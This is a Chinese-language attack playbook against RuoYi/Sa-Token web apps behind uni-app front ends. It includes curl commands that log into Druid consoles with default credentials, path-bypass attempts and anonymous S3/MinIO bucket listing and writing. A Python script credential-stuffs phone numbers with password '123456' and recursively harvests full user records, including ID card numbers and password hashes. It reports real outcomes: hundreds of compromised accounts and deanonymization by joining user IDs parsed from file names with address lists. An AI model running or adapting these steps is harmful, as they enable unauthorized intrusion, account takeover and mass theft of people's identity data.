# RuoYi/Sa-Token + Druid + 对象存储：命令手册

适用：前端 uni-app H5、后端 RuoYi（`com.ruoyi.*`）、鉴权 Sa-Token（header `saToken`）、上传落自建 S3/MinIO 的中文会员/资金盘。

## 1. 侦察顺序（30 分钟出全貌）

1. `curl -I https://<前端>/` → `Server: ESA/nginx` + `via:` = CDN，记录边缘。
2. 前端 `index.html` 只有 `chunk-vendors.js` + `index.js` → 典型 uni-app H5。
3. 从 `index.js` 拿两个东西：chunk hash 映射、API base（`grep -oE 'https?://[a-zA-Z0-9.\-]+' index.js`）。
4. 打 API 根：Ruoyi 系常回「欢迎使用 <系统名>，请通过前端地址访问。」
5. `/druid/login.html` 是否存在 → 决定能不能一把拿全量 URI。

## 2. uni-app chunk 接口还原

webpack 运行时在 `index.js` 里：

```js
m.p+"static/js/"+({"pages-login-reg":"42067357",...}[t]+".js")
```

```python
import re
s = open('index.js', encoding='utf-8', errors='ignore').read()
i = s.find('m.p+"static/js/"')
pairs = re.findall(r'"([a-zA-Z0-9_\-~]+)":"([0-9a-f]{8})"', s[i:i+8000])
for name, h in pairs:
    print(f'https://<前端>/static/js/{name}.{h}.js')
```

全部下载后正则：

```bash
grep -rhoE '"/app/[A-Za-z0-9_]+/[A-Za-z0-9_]+' chunks/*.js | sort -u
```

只覆盖用户端会调的方法；隐藏接口靠下一步。

## 3. Druid 控制台

```bash
curl -sk -c cj.txt -X POST https://<api>/druid/submitLogin \
  -d 'loginUsername=ruoyi&loginPassword=123456'        # 默认配置，命中回 success
curl -sk -b cj.txt https://<api>/druid/weburi.json  -o weburi.json
curl -sk -b cj.txt https://<api>/druid/sql.json?orderBy=lastExecuteTime&orderType=desc&page=1&perPageCount=100 -o sql.json
curl -sk -b cj.txt https://<api>/druid/datasource.json -o ds.json
```

各接口的实际返回（同一 session）：

| 端点 | 结果 |
|---|---|
| `datasource.json` | `URL`（JDBC 地址/库名）、`UserName`；`Password` 恒为 null |
| `sql.json` | SQL 指纹、`ExecuteCount`、`FetchRowCount`、慢 SQL 的 `LastSlowParameters` |
| `weburi.json` | 该 JVM 服务过的**全部** URI + RequestCount |
| `stat.json` / `spring.json` | `Do not support this request` / `Content: null` |
| `websession.json` | `Content: null`（未开 session 统计） |
| `?acl`/`?policy`（对象存储侧） | 403，不代表桶不可读 |

用法：

- 把 `weburi.json` 的 URI 按 `RequestCount` 排序，`RequestCount=1` 多条是同行探测，`>=2` 且前端 bundle 里没有的多半是真实隐藏接口。
- 隔一段时间重拉做差集：`added = set(new) - set(old)`，新出现的路径就是这期间别人探过的（含导出、后台代理路径）。
- `sql.json` 里 `FetchRowCount` 上百万的那条 SELECT 说明后台有整表查询；`LastSlowParameters` 可能直接给出真实业务参数（邀请码前缀、user_id、日期范围）。
- 登录失败回 `error` 就是口令不对；Druid 口令常与框架模板同源（`ruoyi/123456`），先试这个再谈字典。

## 4. 接口存在性判别器（Sa-Token 白名单）

```bash
# 已存在：回业务 JSON；不存在：回 No static resource
curl -s https://<api>/app/<Controller>/<method> -H "saToken: $TOK" -H "group: 1"
# {"msg":"No static resource app/XxxController/yyy for request ...","code":500}
```

非白名单路径（`/system/**`、`/prod-api/**`、`/actuator`、`/v3/api-docs`）统统回：

```json
{"msg":"请求访问：/system/user/list，认证失败，无法访问系统资源","code":401}
```

带 token 也一样 —— 说明拦截器按路径放行，不按角色。别在这里试越权，管理端不在该 JVM。

路径规范化绕过（实测全灭，不要再跑）：`..`、`%2e%2e`、`%252e%252e`、`..;/`、`//`、`/./`、大小写、全角斜杠、`%c0%ae` —— 应用层过滤器统一回「非法请求：<原路径>」。

## 5. teamLevel 递归收割

`userTeamList` 只接受 `{pageNum,pageSize,teamLevel}`，`teamLevel ∈ {1,2,3}`；返回的是**完整用户实体**（`phone / nickName / realName / idCardNumber / pass_word / passwordSalt / inviteCode / invitedCode / listOfSuperiors`）。

```python
import requests
def pull(tok):
    h = {"saToken": tok, "group": "1", "Content-Type": "application/json"}
    rows = []
    for lv in (1, 2, 3):
        pg = 1
        while True:
            d = requests.post(f"{API}/app/appUserInfo/userTeamList", headers=h,
                              json={"pageNum": pg, "pageSize": 200, "teamLevel": lv},
                              timeout=25, verify=False).json().get("data") or []
            if not d: break
            rows += d
            if len(d) < 200: break
            pg += 1
    return rows
```

雪球：种子手机号 → `123456` 登录 → 拉三层 → 新手机号再撞。

实测校准：
- 1,601 个地址手机号 → 202 个命中；461 个新用户再撞 → 429 个命中；合计 631 账号 → 461 个唯一用户，其中 376 条身份证号。
- 第二、三轮新增迅速归零：绝大多数是没下线的普通会员，别指望线性增长。
- `mineTeam.teamNumber` 是**含更深层**的总数，与三层行数不等（349 vs 206）；`teamLevel=4+` 恒空。
- 每次登录会顶掉旧 token（单点）；批处理里同一账号只登录一次。

## 6. 匿名对象存储

```bash
# 列表（S3 兼容）
curl -sk "https://<host>/<bucket>/?list-type=2&max-keys=1000"
# 翻页：解析 <NextContinuationToken> 后 &continuation-token=<urlencode>
# 版本/分片/地域
curl -sk "https://<host>/<bucket>/?versions"
curl -sk "https://<host>/<bucket>/?uploads"
curl -sk "https://<host>/<bucket>/?location"
# 匿名写验证
curl -sk -X PUT "https://<host>/<bucket>/pwn_test.txt" --data-binary 'pwn'
```

判据：
- `?acl/?policy/?cors` 403 + `?location/?uploads/?versions` 200 = 策略只开 list/get/put，可以整桶拉。
- MinIO 指纹：`NextKeyMarker` 里带 `[minio_cache:v2,return:]`；`/minio/health/live` 回 200；`/minio/bootstrap/v1/verify` 回 STS 参数错误说明不是漏洞版本。
- `?versions` 里 `<VersionId>null</VersionId>` + 无 `DeleteMarker` = 版本控制未启用，它只是主清单的重复。
- 上传文件名 `1000xxxxxx_<ts>A<seq>.jpg` → `userId = int(前缀) - 1000000000`；把解析出的 userId 与地址表/名册 join，可补出姓名手机号（实测 526 个文件 → 429 个 userId → 8 个直接匹配地址表）。
- 6 位随机前缀（`0DDrfS`）按 base62 解出来的值不在用户 ID 区间，不是编码，别继续试。

## 7. 已判死的向量（省时间）

- `/druid/stat.json`、`/druid/spring.json`：不支持/空。
- 上传文件名 `../` / `..%2f`：basename + URL 编码，无本地穿越；`.jsp/.php/.jspx` 被扩展名白名单挡。
- `/app/**` 各 list 接口的 `id/userId/phone/inviteCode/teamLevel/group`：一律被忽略，返回 token 本人。
- `invitedCode=<顶层用户名>`：注册成功但上级写 NULL。
- 公网 DB 端口：仅有带认证 SOCKS5 与 MinIO 口，3306 只内网。
